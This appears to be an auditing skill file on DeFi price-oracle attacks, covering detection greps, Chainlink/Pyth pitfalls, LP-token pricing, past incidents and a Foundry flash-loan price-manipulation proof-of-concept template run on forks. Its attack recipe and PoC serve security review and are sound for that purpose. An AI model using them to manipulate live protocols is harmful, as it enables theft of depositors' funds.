---
name: oracle_manipulation
description: "Price-oracle attacks and review: spot-price flash-loan manipulation, TWAP cost, Chainlink staleness/decimals/sequencer feeds, Pyth and Redstone pitfalls, LP-token pricing; Foundry manipulation PoC."
---

# Oracle Manipulation and Oracle Misuse

A protocol that acts on a price (borrow limit, liquidation, mint, swap quote, vault share value)
is only as safe as the cheapest way to move or freeze that price for one transaction. This
is the largest loss class in DeFi. It is a real finding when you can show: **(a)** the price
source, **(b)** how it is moved or goes stale, **(c)** the protocol action taken on the bad price,
**(d)** the attacker's profit exceeds the cost, using on-chain numbers at a fork block.
Noise: "oracle could be manipulated" with no capital-vs-liquidity math; Chainlink-only
protocols whose feed has a 0.5% deviation/1h heartbeat and a sane market; programs that list
"price oracle manipulation / flash-loan attacks" as out of scope (read the scope first).
Flash-loan providers are in `defi_exploits`; read-only reentrancy on
`get_virtual_price` is in `reentrancy` and `amm_dex_math`.

## Where it hides

- Lending/borrowing: collateral and debt valuation, liquidation thresholds, health factor.
- Stablecoin/CDP mint, synthetic asset mint/redeem, perps mark price and funding.
- Vaults/strategies that price LP tokens, yield tokens, or other vault shares (`convertToAssets`).
- Governance/treasury code that swaps at `getAmountsOut` quotes; "fair price" checks done on-chain.
- Auctions, options, NFT lending floor prices, bridges pricing fees, rebasing/wrapped tokens (stETH/wstETH ratio, rETH).
- Any `getReserves`, `slot0`, `balanceOf(pair/pool)`, `totalAssets/totalSupply`, `get_dy`, `quote*` used as a price.

## Detection

Grep the in-scope source:

```bash
grep -rnE "getReserves|slot0\(|\.observe\(|consult\(|latestRoundData|latestAnswer|getPrice|getPriceUnsafe|price\(|get_dy|get_virtual_price|getRate\(|convertToAssets|totalAssets\(\)|balanceOf\(address\(this\)\)|getAmountsOut|quoteExactInput" src/ contracts/
slither . --detect incorrect-equality,unused-return,divide-before-multiply   # unused-return catches ignored latestRoundData fields
slither . --print call-graph   # follow from the price getter to every state-changing consumer
```

| Code signal | Meaning |
|---|---|
| `getReserves()` / `slot0().sqrtPriceX96` / `balanceOf(pair)` ratio used directly | spot price, movable in one tx; the flash-loan cost is the only barrier |
| `latestAnswer()` or `latestRoundData()` with only `price` read | no staleness, no `answeredInRound`, no `price > 0`, no min/max check |
| `price` is `int256` cast to `uint256` without `> 0` | negative or zero answer wraps / zero-divides |
| Feeds with different decimals multiplied (ETH/USD 8 dec, token/ETH 18 dec) | decimal scaling bug: collateral mis-valued by 1e10 |
| `observe([1800,0])` with TWAP window < 30 min or pool cardinality 1 | cheap to manipulate / observations not populated, reverts or returns spot |
| `observe` not wrapped, protocol reverts when observations stale | oracle DoS freezes liquidations (bad-debt angle) |
| `pyth.getPriceUnsafe` or no check of `publishTime`, `conf` | stale/uncertain price accepted |
| `updatePriceFeeds(data)` result trusted, but caller passes `data` | an attacker's update message accepted without checking the feed id/ price age |
| LP price `(r0*p0 + r1*p1)/totalSupply` | manipulable via reserves; use fair-reserves formula |
| Share-price collateral `vault.convertToAssets(1e18)` | donation-inflatable |
| Same oracle read before and after the user's own swap in one tx | self-manipulation path |

## Spot-price oracles and flash loans

Attack shape (all in one tx):
1. Flash-borrow token A (Balancer 0 fee, Aave, Uniswap v3 flash, Morpho).
2. Swap A→B in the pool the protocol reads, moving the spot price of B up by a lot.
3. Call the protocol: borrow against B (inflated), mint, or liquidate a victim whose collateral is now undervalued.
4. Swap back (or not); repay the flash loan; keep the difference.

Variants:
- **Pool balance read**: `token.balanceOf(pool)/otherBalance` as price. Donate or swap, and the price moves with no fee.
- **Quote-then-act in the same pool**: `getAmountsOut` on the pool you then trade through is path-consistent, but the *protocol's* internal accounting using that quote can be moved.
- **Cross-asset**: oracle for token X derived from a thin X/WETH pool while X is accepted as collateral on a deep money market (Mango/Inverse-class).
- **Sandwiching the protocol's own swap** (harvest/compound/rebalance with `amountOutMin=0`): moves protocol funds to the attacker. Often MEV-excluded; accepted if callable by anyone and amounts are large (see Tells).

Cost model: to move a constant-product pool price by factor `k` (price ×k) you must swap in about `L·(√k − 1)` of the side that gets cheaper (pool side worth `L`, before fee): +30% price ≈ `0.14·L`, 2× ≈ `0.41·L`. Profit must exceed `2·fee·input + flash fee + gas`.

## TWAP oracles

- A TWAP over window `W` is only moved as much as the manipulated price × fraction of the window that the price was held. A one-block manipulation of ratio `r` shifts a W-second TWAP by about `r · blocktime / W` in log price. Multi-block control (validator MEV after the Merge, builder-proposer collusion on a chain with few proposers, or sequencer on L2) raises the practical risk; Uniswap's own analysis puts cost as a function of pool liquidity and window.
- Window too short (≤ 10–15 min) on thin pools is a legitimate finding; ≥ 30 min on deep pools is not.

## Chainlink

Correct consumer:

```solidity
(uint80 roundId, int256 answer,, uint256 updatedAt, uint80 answeredInRound) = feed.latestRoundData();
require(answer > 0, "bad price");
require(updatedAt != 0 && block.timestamp - updatedAt <= HEARTBEAT[asset] + GRACE, "stale");
// answeredInRound >= roundId is legacy (v2 aggregators); keep it, it's cheap
require(answeredInRound >= roundId, "incomplete round");
// minAnswer/maxAnswer: aggregator.minAnswer()/maxAnswer() — reject answer == min or max (circuit breaker clamp)
uint8 d = feed.decimals(); price = uint256(answer) * 1e18 / 10**d;
```

Review checklist:
- **Staleness**: `updatedAt` checked against the feed's own heartbeat (ETH/USD 3600 s on mainnet; many L2/altcoin feeds 86400 s). One global threshold for all feeds is a bug: either too tight (DoS, wrongful liquidation freeze) or too loose.

## Pyth and Redstone (pull oracles)

The price is not on-chain until someone posts a signed update; the protocol must make sure the update is fresh, bound to the right feed and that its own action uses it.

- Pyth: `getPriceUnsafe(id)` skips staleness; `getPriceNoOlderThan(id, age)` enforces it. `updatePriceFeeds{value: fee}(updateData)` requires the caller to pay `getUpdateFee`; protocols that don't forward the fee revert (DoS), or refund wrongly.
- Check `price.conf`: confidence interval is a ±; a conf/price ratio > 1–2% means the aggregate is unreliable. Lending protocols should use `price - conf` for collateral and `price + conf` for debt. Not doing this is a Medium on volatile/low-liquidity feeds.

## LP-token and wrapped-asset pricing

Naive `value = (r0*p0 + r1*p1) / totalSupply` is manipulable: swapping changes `r0, r1` while the invariant stays; value jumps by the price impact. Fair pricing uses `k` and external prices (Alpha Homora v2 / Warp fix):

```solidity
// Uniswap v2 fair LP price (per 1e18 LP, prices p0, p1 from Chainlink, same quote unit)
uint256 sqrtK = Math.sqrt(r0 * r1);                 // not r0, r1 individually
price = 2 * sqrtK * Math.sqrt(p0 * p1) / totalSupply;
```

- Include fee-on-transfer `kLast` accounting (`_mintFee`): pending protocol fee changes `totalSupply`.
- Curve/Balancer LPs: price from `get_virtual_price()` × min(external prices of underlying) — and `get_virtual_price` itself is reentrancy-sensitive (see `amm_dex_math`). Balancer `getRate()`/BPT price manipulable via join/exit callbacks.
- Rebasing/yield-bearing tokens: stETH, wstETH rate, rETH `getExchangeRate`, sDAI `convertToAssets`: usually fine as rate oracles but check the rate source can't be donated: a vault share (see `vault_share_accounting`) is manipulable; Lido's stETH rate is not.
- **Donation**: any price that is `balanceOf(this)/totalSupply` of an asset the attacker can send tokens to (Euler donation attack, Cream's yUSD/Yearn share price). Mitigation: internal accounting instead of `balanceOf`.

## Oracle choice per asset (what a good design looks like)

| Asset | Reasonable oracle | Bad |
|---|---|---|
| ETH, BTC, majors | Chainlink with heartbeat + sequencer check | single AMM spot |
| Long-tail ERC20 | Uniswap v3 TWAP ≥ 30 min on deep pool (+ circuit breaker), or a conservative cap on LTV/borrow cap | spot, v2 `getReserves` |
| LP tokens | fair-reserves with external prices | reserve ratio |
| Stable / pegged | Chainlink with deviation check; don't hard-code $1 for borrowed side | hard-coded 1e18 |
| Liquid staking | exchange-rate oracle × ETH/USD, with depeg band | wstETH priced as ETH |
| Vault shares | external price × convertToAssets from a vault with virtual-share defence | share price from low-liquidity vault |

## Exploitation: flash-loan manipulation PoC (Foundry)

```solidity
// test/OracleManip.t.sol  — forge test --fork-url $RPC --fork-block-number N -vvv
pragma solidity ^0.8.20;
import "forge-std/Test.sol";
import {IERC20} from "forge-std/interfaces/IERC20.sol";

interface IBalancerVault { function flashLoan(address r, address[] calldata t, uint256[] calldata a, bytes calldata d) external; }
interface IUniV2Router { function swapExactTokensForTokens(uint,uint,address[] calldata,address,uint) external returns (uint[] memory); }
interface ITarget { function borrow(address asset, uint256 amount) external; function deposit(address asset, uint256 amount) external; }

contract OracleManip is Test {
    address constant BAL = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
    IERC20 constant WETH = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    IERC20 constant USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    ITarget target = ITarget(address(0)); // TODO
    IUniV2Router router = IUniV2Router(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);

    function setUp() public { vm.createSelectFork(vm.envString("RPC"), 18_000_000); }

    function test_exploit() public {
        uint256 before = USDC.balanceOf(address(this));
        address[] memory t = new address[](1); t[0] = address(WETH);
        uint256[] memory a = new uint256[](1); a[0] = 50_000 ether;
        IBalancerVault(BAL).flashLoan(address(this), t, a, "");   // log pool depth BEFORE: that's your economics
        uint256 profit = USDC.balanceOf(address(this)) - before;
        emit log_named_decimal_uint("profit USDC", profit, 6);
        assertGt(profit, 0);
    }

    function receiveFlashLoan(address[] memory t, uint256[] memory a, uint256[] memory fee, bytes memory) external {
        // 1. push the spot price the target reads
        WETH.approve(address(router), type(uint256).max);
        address[] memory path = new address[](2); path[0] = address(WETH); path[1] = address(USDC);
        router.swapExactTokensForTokens(a[0], 0, path, address(this), block.timestamp);
        // 2. act on the bad price (deposit manipulated asset, borrow the other)
        // target.deposit(...); target.borrow(...);
        // 3. unwind: swap back, accounting for fees; repay a[0] + fee[0]
        // (a swap back may leave you short: the profit comes from step 2)
        WETH.transfer(BAL, a[0] + fee[0]);
    }
}
```

## Variants and edge cases

- Chains: BSC/Polygon/Avalanche feeds have different heartbeats; zkSync uses different sequencer logic; Arbitrum Sequencer feed address differs per chain; Base/Optimism have their own.
- Solidity: `int256 → uint256` casts don't revert in unchecked; `price * 1e18 / 10**decimals` with `decimals > 18` underflows exponent.
- Uniswap v3 pool with fee tiers 0.01–1%: a fake pool for a real pair has a different price; v4: hooks can return arbitrary data, `getSlot0` via StateLibrary; v4 has no built-in TWAP, hooks/oracle hook needed.
- Chainlink OCR upgrades change aggregators behind the proxy: `getRoundData(roundId)` with cached roundIds can break (phase id in upper 16 bits).
- ERC4626 `convertToAssets` as price on Morpho Blue / Euler v2 oracles: defence is the oracle's own adapter (e.g. `ChainlinkOracle` with vault conversion sample); look at the oracle factory used.
- Time: `block.timestamp - updatedAt` underflows when `updatedAt > block.timestamp` on some L2s with skewed timestamps; use a check.

## Tooling (sandbox)

```bash
cast call $FEED "latestRoundData()(uint80,int256,uint256,uint256,uint80)" --rpc-url $RPC --block $N
cast call $FEED "decimals()(uint8)"; cast call $AGG "minAnswer()(int192)"; cast call $AGG "maxAnswer()(int192)"   # aggregator behind the proxy: cast call $FEED "aggregator()(address)"
cast call $POOL "slot0()" ; cast call $POOL "observe(uint32[])(int56[],uint160[])" "[1800,0]"
forge test --fork-url $RPC --fork-block-number $N --match-test test_exploit -vvvv
slither . --detect unused-return,incorrect-equality,divide-before-multiply
echidna . --contract OracleInvariants --config echidna.yaml   # property: price within X% of reference after any call sequence
```

Read-only RPC and local forks only; never broadcast. Compute pool depth with `cast call $PAIR "getReserves()"`.

## Proof standard and triage reality

- Include: fork block, price source and its value before/after, flash-loan source and available liquidity, step-by-step balances, net profit after fees, and the protocol's loss (bad debt amount / drained collateral).
- Severity: direct theft / insolvency via one-tx manipulation of a deep-TVL protocol = Critical/High. Needs stale feed during a market event = Medium (Sherlock/C4 usually Medium for sequencer and stale-price omissions). Missing `answeredInRound` alone = Low/Info.
- Common invalid reasons: out-of-scope "oracle manipulation"/MEV, assets not actually listed, requires admin to add a malicious feed, cost exceeds profit, depends on a depeg the protocol explicitly accepts, known issue in prior audit, theoretical staleness within a heartbeat the protocol documents.

## Tells from real findings

- Mango Markets: MNGO perps price on a thin spot market pumped; $100M+ borrowed against inflated unrealized PnL. (Incident: Mango Markets, 2022-10-11, ~$114M)
- Harvest Finance: flash-loaned USDT/USDC swaps through Curve y pool to move the price the vault used for share pricing, then deposit/withdraw. (Incident: Harvest, 2020-10-26, ~$24M)
- Inverse Finance: a SushiSwap INV/WETH TWAP too short; a flash-loan-sized swap moved the Keep3r-fed oracle, then borrow. (Incident: Inverse Finance, 2022-04-02, ~$15.6M)
- Cream Finance: yUSD share price inflated by donation to the Yearn vault, then borrow against it. (Incident: Cream v1, 2021-10-27, ~$130M)
- Venus/Blizz: LUNA fell below Chainlink's `minAnswer`, feed clamped at the minimum, borrowers borrowed against inflated LUNA. (Incident: Venus, 2022-05-13, ~$11M bad debt)
- Balancer 2023 BPT/`getRate` read-only reentrancy and the 2025 Balancer V2 rounding exploit are covered in `amm_dex_math`.
- Sequencer-uptime checks missing on Arbitrum/Optimism deployments is a recurring Medium in Code4rena and Sherlock lending/perp contests (not individually cited here; search Solodit for "sequencer uptime" to copy the accepted wording and PoC style).
- Zellic assessed Perennial vaults for an ERC4626 inflation attack that also fed price: Critical. (Zellic report: Perennial, Critical)

## Reference files

Longer material moved out of this file word for word. Load one when you need it, e.g. `references/detection.md`:

- `references/detection.md` — the rest of "Detection" (the later part of that section).
- `references/twap_oracles.md` — the rest of "TWAP oracles" (the later part of that section).
- `references/chainlink.md` — the rest of "Chainlink" (the later part of that section).
- `references/pyth_and_redstone_pull_oracles.md` — the rest of "Pyth and Redstone (pull oracles)" (the later part of that section).
- `references/exploitation_flash_loan_manipula.md` — the rest of "Exploitation: flash-loan manipulation PoC (Foundry)" (the later part of that section).
